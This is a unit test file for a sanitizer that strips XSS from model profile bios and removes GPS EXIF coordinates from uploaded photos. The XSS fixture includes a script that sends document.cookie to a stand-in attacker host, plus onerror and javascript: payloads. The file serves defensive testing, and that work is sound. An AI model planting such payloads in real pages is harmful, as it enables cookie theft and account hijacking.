/**
 * apps/api/src/media/media-sanitizer.test.ts
 * Pruebas unitarias de sanitización HTML y purga de coordenadas GPS EXIF
 */

import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { MediaAndBioSanitizer } from './media-sanitizer.ts';

describe('Fase 4 - Sanitización HTML (DOMPurify rules) y Purga EXIF/GPS (Sharp/FFmpeg rules)', () => {
  it('elimina scripts XSS y atributos onerror/onclick de las biografías de las modelos', () => {
    const sanitizer = new MediaAndBioSanitizer();
    const maliciousBio = `
      <div class="banner">LET YOUR GODDESS DAZZLE YOU</div>
      <script>fetch('https://steal.evil/cookie?c=' + document.cookie)</script>
      <img src="x" onerror="alert(1)" />
      <a href="javascript:Evil()">Click</a>
    `;

    const clean = sanitizer.sanitizeProfileHtml(maliciousBio);
    assert.ok(clean.includes('LET YOUR GODDESS DAZZLE YOU'));
    assert.equal(clean.includes('<script>'), false);
    assert.equal(clean.includes('onerror'), false);
    assert.equal(clean.includes('javascript:'), false);
  });

  it('purga coordenadas GPS EXIF de fotos subidas por la modelo y convierte a WebP con marca de agua', () => {
    const sanitizer = new MediaAndBioSanitizer();
    const asset = sanitizer.processAndStripMedia(
      {
        fileName: 'foto_medellin_poblado.jpg',
        mimeType: 'image/jpeg',
        sizeBytes: 1_200_000,
        exifMetadata: {
          gpsLatitude: 6.2088,
          gpsLongitude: -75.5659,
          cameraModel: 'iPhone 16 Pro'
        }
      },
      'valentina_cams'
    );

    assert.equal(asset.exifStripped, true);
    assert.equal(asset.gpsCoordinatesRemoved, true);
    assert.equal(asset.optimizedFormat, 'image/webp');
    assert.equal(asset.watermarkApplied, true);
  });
});
